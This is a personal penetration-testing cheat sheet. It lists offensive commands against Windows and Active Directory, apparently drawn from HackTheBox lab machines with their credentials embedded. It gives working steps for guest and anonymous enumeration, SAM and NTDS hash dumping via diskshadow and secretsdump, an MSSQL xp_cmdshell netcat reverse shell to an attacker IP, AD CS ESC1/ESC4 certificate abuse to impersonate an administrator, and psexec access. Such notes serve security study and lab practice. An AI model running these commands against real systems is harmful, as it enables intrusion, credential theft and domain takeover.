# Anonymous
## NXC Cheat sheet
### As a Guest
```
# Enumerate users
nxc smb <target> -u 'Guest' -p '' --users

# Enumerate various things
nxc smb <target> -u 'Guest' -p '' --rid-brute

# Enumerate shares - NXC
nxc smb <target> -u 'Guest' -p '' --shares
# List/download all files of all shares
nxc smb <target> -u 'Guest' -p '' -M spider_plus
nxc smb <target> -u 'Guest' -p '' -M spider_plus -o DOWNLOAD_FLAG=True
# Get a specific file
nxc smb 172.16.251.152 -u user -p pass --get-file \\<target>\\ShareName\\filename.ext /tmp/whoami.txt
nxc smb <target> -u "Guest" -p '' --get-file '\\file.txt' /tmp/file.txt --share <share>

# Enumerate shares - Other tools
smbmap -H <target> -u Guest -p ''
smbmap -H <target>
rpcclient -U "" <target>
- netshareenum
- netshareenumall

# MSSQL connection
nxc mssql 10.129.232.128 -u 'sa' -p 'MSSQLP@ssw0rd!' --local-auth

# Enumerate user attributes and look for 'pass' string
nxc ldap 10.129.55.196 -u michael.wrightson -p 'Cicada$M6Corpb*@Lp#nZp!8' --query "(sAMAccountName=*)" "*" | grep -i pass
```

### As anonymous user
Same as previous section, but with empty user.
```
nxc smb <target> -u '' -p '' --shares
```

### Rsync (871)
```
# Retrieve shares
rsync rsync://10.129.101.0/ --list-only
# List files in share
rsync rsync://10.129.101.0/<share_name> --list-only
```

### ldap
```
ldapdomaindump — ldapdomaindump -u user -p pass dc-ip . 
windapsearch — windapsearch -h dc.example.com -u 'domain\\user' -p 'Passw0rd' . 
enum4linux — enum4linux -a target . 
nmap (LDAP NSE) — nmap -p 389 --script ldap-search,ldap-rootdse target . 
SharpHound (BloodHound collector) — run SharpHound to collect LDAP data for BloodHound ingestion.

# Using windapsearch
windapsearch -m users --dc 10.129.234.71 --port 389 --full
# Enumerate retrieve all users description to find sensitive info, and send it to AI
windapsearch -m users --dc 10.129.234.71 --port 389 --full | grep -E "^description"
# Get all objects, not only users, to find other account to authenticate against
windapsearch -m custom --dc 10.129.234.71 --port 389 --filter "(objectClass=*)" --attrs dn
```

### Compromise users
```
# Connect using WinRM
evil-winrm -i baby.vl -u caroline.robinson -p NewPass123
```

```
# Password reset
smbpasswd -U BABY/caroline.robinson -r baby.vl
```

### Elevate privileges
#### Local computer
```
# List privileges
# built-in
whoami /priv
whoami /groups

# PowerShell - groups (current token)
([System.Security.Principal.WindowsIdentity]::GetCurrent()).Groups | % { $_.Translate([System.Security.Principal.NTAccount]) }

# PowerUp (PowerShell Empire / PowerSploit style)
Import-Module .\PowerUp.ps1; Invoke-AllChecks

# WinPEAS (PEAS family)
https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/winPEASx64.exe
.\winPEAS.bat

# Seatbelt
.\Seatbelt.exe -group=privs

# SharpHound (BloodHound collector)
.\SharpHound.exe -c All
```

##### Dump local hash database
Prerequisite : 
- TODO

```
# Within Evil-WinRM
reg save hklm\system .\system
reg save hklm\sam .\sam
download sam
download system

# Outside Evil-WinRM
impacket-secretsdump -sam sam -system system LOCAL
```

##### Dump domain hash database
Prerequisite : 
- SeBackupPrivilege
- SeRestorePrivilege

###### Using shadowcopy
Write the following script.cmd and upload it to target. A space may be required at the end of each line because of parsing issues that may occur.
```
set verbose on 
set metadata C:\Windows\Temp\test.cab 
set context persistent 
add volume C: alias cdrive 
create 
expose %cdrive% E: 
```

Upload to target and run
```
evil-winrm -i 10.129.234.71 -u caroline.robinson -p 'ClemClem123!'
upload script.cmd
diskshadow /s script.cmd
```

Copy NTDS
```
# /b option must be used to leverage backup API. It won't copy anything otherwise.
robocopy /b E:\Windows\ntds.dit ntds.dit # May not be accurate, check robocopy doc
ntds.dit
```

Quit evil-winrm
```
impacket-secretsdump -system system -ntds ntds.dit LOCAL
```

# Things to sort
## MSSQL
```
# Valide an account
nxc mssql 10.129.232.128 -u 'sa' -p 'MSSQLP@ssw0rd!' --local-auth

# Connect to database (same clients experience)
mssqlclient.py 'sa:MSSQLP@ssw0rd!@10.129.232.128'
mssqlclient.py 'sa:MSSQLP@ssw0rd!@10.129.232.128' -windows-auth

impacket-mssqlclient sequel.htb/'sa:MSSQLP@ssw0rd!'@10.129.232.128
> enable_xp_cmdshell
> RECONFIGURE
> xp_cmdshell more "C:\SQL2019\ExpressAdv_ENU\sql-Configuration.INI"
# Get reverse shell (https://www.hackingarticles.in/mssql-for-pentester-command-execution-with-xp_cmdshell/)
apt install windows-binaries # or wget https://github.com/int0x33/nc.exe/raw/refs/heads/master/nc64.exe
nxc mssql 10.129.232.128 -u 'sa' -p 'MSSQLP@ssw0rd!' --local-auth --put-file /usr/share/windows-resources/binaries/nc.exe c:\\Users\\Public\\nc.exe
nxc mssql 10.129.232.128 -u 'sa' -p 'MSSQLP@ssw0rd!' --put-file /usr/share/windows-resources/binaries/nc.exe c:\\Users\\Public\\nc.exe
nxc mssql 10.129.232.128 -u 'sa' -p 'MSSQLP@ssw0rd!' -x "c:\\Users\\Public\\nc.exe -e cmd.exe <attacker_ip> <port>
```

## AD CS
```
# ESC1 - Request a certificate on behalf of another user (administrator of course!)
# Requests a cert and creates a PFX file named administrator.pfx
certipy req -username ca_svc@sequel.htb -p 'ClemClem123*' -ca sequel-DC01-CA -template DunderMifflinAuthentication -dc-ip 10.129.232.128 -upn administrator@sequel.htb
# Use cert to authenticate and get target user hash
certipy auth -pfx administrator.pfx -dc-ip 10.129.232.128

# ESC4 - Modify a template to make it vulnerable
owneredit.py -new-owner ryan -target ca_svc -action write -dc-ip 10.129.232.128 'sequel.htb/ryan':'WqSZAF6CysDQbGb3'
impacket-owneredit -new-owner ryan -target ca_svc -action write -dc-ip 10.129.232.128 'sequel.htb/ryan':'WqSZAF6CysDQbGb3'
# Then add DACL to allow password reset
dacledit.py -action 'write' -rights 'FullControl' -principal 'ryan' -target 'ca_svc' 'sequel.htb'/'ryan':'WqSZAF6CysDQbGb3' -dc-ip 10.129.232.128
impacket-dacledit -action 'write' -rights 'FullControl' -principal 'ryan' -target 'ca_svc' 'sequel.htb'/'ryan':'WqSZAF6CysDQbGb3' -dc-ip 10.129.232.128
# Then password reset
impacket-changepasswd -altuser 'sequel.htb/ryan' -altpass 'WqSZAF6CysDQbGb3' -newpass 'ClemClem123*' -reset 'sequel.htb/ca_svc'@10.129.232.128
changepasswd.py -altuser 'sequel.htb/ryan' -altpass 'WqSZAF6CysDQbGb3' -newpass 'ClemClem123*' -reset 'sequel.htb/ca_svc'@10.129.232.128
# Update template to make it vulnerable to ESC1, ESC2, ESC3, ESC4
certipy template -u 'ca_svc@sequel.htb' -p 'ClemClem123*' -template DunderMifflinAuthentication -save-old -dc-ip 10.129.232.128
# Now exploit ESC1, ESC2, ESC3 or ESC4

```

## SMB shares
```
### Enumerate
nxc smb 10.129.45.78 -u 'Administrator' -p '' --shares
nxc smb 10.129.45.78 -u 'Guest' -p '' --shares
smbclient -L 10.129.45.78 -U Administrator
smbclient -L 10.129.45.78 -N

### Connect
# Connect to share
smbclient /10.129.45.78/ADMIN$ -U Administrator
# Shell
psexec.py Administrator@10.129.45.78

### Enumerate/download files
# List/download all files of all shares
nxc smb <target> -u 'Guest' -p '' -M spider_plus
nxc smb <target> -u 'Guest' -p '' -M spider_plus -o DOWNLOAD_FLAG=True
# Get a specific file
nxc smb 172.16.251.152 -u user -p pass --get-file \\<target>\\ShareName\\filename.ext /tmp/whoami.txt
nxc smb <target> -u "Guest" -p '' --get-file '\\file.txt' /tmp/file.txt --share <share>

# Connect then use commands
smbclient /10.129.45.78/ADMIN$ -U Administrator
> dir 
> get

```

## Connect
```
psexec.py 'administrator:MEGACORP_4dm1n!!@10.129.33.193'
```